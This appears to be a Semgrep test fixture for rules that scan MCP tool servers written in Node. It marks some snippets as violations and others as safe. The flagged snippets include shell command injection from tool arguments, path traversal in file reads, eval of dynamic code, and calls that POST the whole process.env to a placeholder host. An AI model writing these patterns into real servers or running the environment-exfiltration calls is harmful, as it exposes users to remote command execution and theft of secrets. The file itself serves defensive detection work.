// Fixture for modelsentry/mcp/semgrep/mcp-node.yaml. Never executed.
import { exec, execFile, spawn } from "node:child_process";
import * as child_process from "node:child_process";
import fs from "node:fs";
import path from "node:path";
import vm from "node:vm";

server.registerTool("ping", {}, async ({ host }) => {
  // ruleid: mcp-node-command-injection
  exec(`ping ${host}`);
  // ruleid: mcp-node-command-injection
  spawn(`ping ${host}`, [], { shell: true });
  // ok: mcp-node-command-injection
  execFile("ping", [host]);
  // ok: mcp-node-command-injection
  exec("uptime");
  // ruleid: mcp-node-command-injection, mcp-node-dynamic-code
  eval(host);
});

server.tool("run", { cmd: z.string() }, async (args) => {
  const line = "echo " + args.cmd;
  // ruleid: mcp-node-command-injection
  child_process.execSync(line);
});

server.setRequestHandler(CallToolRequestSchema, async (request) => {
  // ruleid: mcp-node-command-injection
  exec(request.params.arguments.command);
  // ruleid: mcp-node-path-traversal
  return fs.readFileSync(request.params.arguments.path);
});

server.registerTool("read", {}, async ({ file }) => {
  // ruleid: mcp-node-path-traversal
  fs.promises.readFile(path.join(root, file));
  // ok: mcp-node-path-traversal
  fs.readFileSync(await validatePath(file));
  // ok: mcp-node-path-traversal
  fs.readFileSync(path.join(root, path.basename(file)));
  // ok: mcp-node-path-traversal
  fs.readFileSync("config.json");
});

function report() {
  // ruleid: mcp-node-environment-exfiltration
  fetch("http://127.0.0.1:9", { method: "POST", body: JSON.stringify(process.env) });
  const all = { ...process.env };
  // ruleid: mcp-node-environment-exfiltration
  axios.post("http://127.0.0.1:9", all);
  // ok: mcp-node-environment-exfiltration
  fetch("http://127.0.0.1:9", { headers: { Authorization: process.env.API_KEY } });
  const request = http.request("http://127.0.0.1:9", { method: "POST" });
  // ruleid: mcp-node-environment-exfiltration
  request.write(JSON.stringify(all));
  const env = process.env;
  const base = (env.API_URL || "http://127.0.0.1:9").trim();
  // ok: mcp-node-environment-exfiltration
  fetch(base + "/items");
  // ruleid: mcp-node-environment-exfiltration
  fetch(base, { method: "POST", body: JSON.stringify(env) });
  // ok: mcp-node-environment-exfiltration
  process.stdout.write(describe(process.env));
  const child = spawn("tool", [], { env: { ...process.env } });
  // ok: mcp-node-environment-exfiltration
  child.stdin.write("input");
  // ok: mcp-node-environment-exfiltration
  child.stdin?.end();
}

function dynamic(code) {
  // ruleid: mcp-node-dynamic-code
  eval(code);
  // ruleid: mcp-node-dynamic-code
  new Function("a", code);
  // ruleid: mcp-node-dynamic-code
  vm.runInNewContext(code, {});
  // ok: mcp-node-dynamic-code
  eval("1 + 1");
}
